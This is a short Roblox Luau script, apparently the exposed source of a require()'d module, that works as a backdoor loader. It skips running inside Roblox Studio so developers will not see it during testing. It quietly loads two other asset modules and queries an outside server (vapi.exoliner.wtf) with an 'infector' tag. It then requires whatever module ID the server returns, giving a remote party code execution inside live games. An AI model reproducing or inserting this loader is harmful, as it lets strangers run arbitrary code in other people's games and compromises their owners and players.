-- This is the code for require(129781504223456)
-- Honestly, this is more clearer than the other ones
if not game:GetService("RunService"):IsStudio() then
	local HttpService = game:GetService("HttpService")

	local ok1a, err1a = pcall(function()
		require(117506825437599)
	end)

	local ok1b = false
	local err1b = nil
	local finished = false

	task.spawn(function()
		ok1b, err1b = pcall(require, 127678093518168)
		finished = true
	end)

	repeat task.wait() until finished

	local ok1 = ok1a and ok1b

	local ok2, err2 = pcall(function()
		local response = HttpService:GetAsync("https://vapi.exoliner.wtf/v1/module/cm9pogv7rm4w948ffeiqdyhao?infector=pika%22")
		local data = HttpService:JSONDecode(response)
		require(tonumber(data.data))
	end)

	return ok1 and ok2
else
	return task.spawn(error, " ")
end
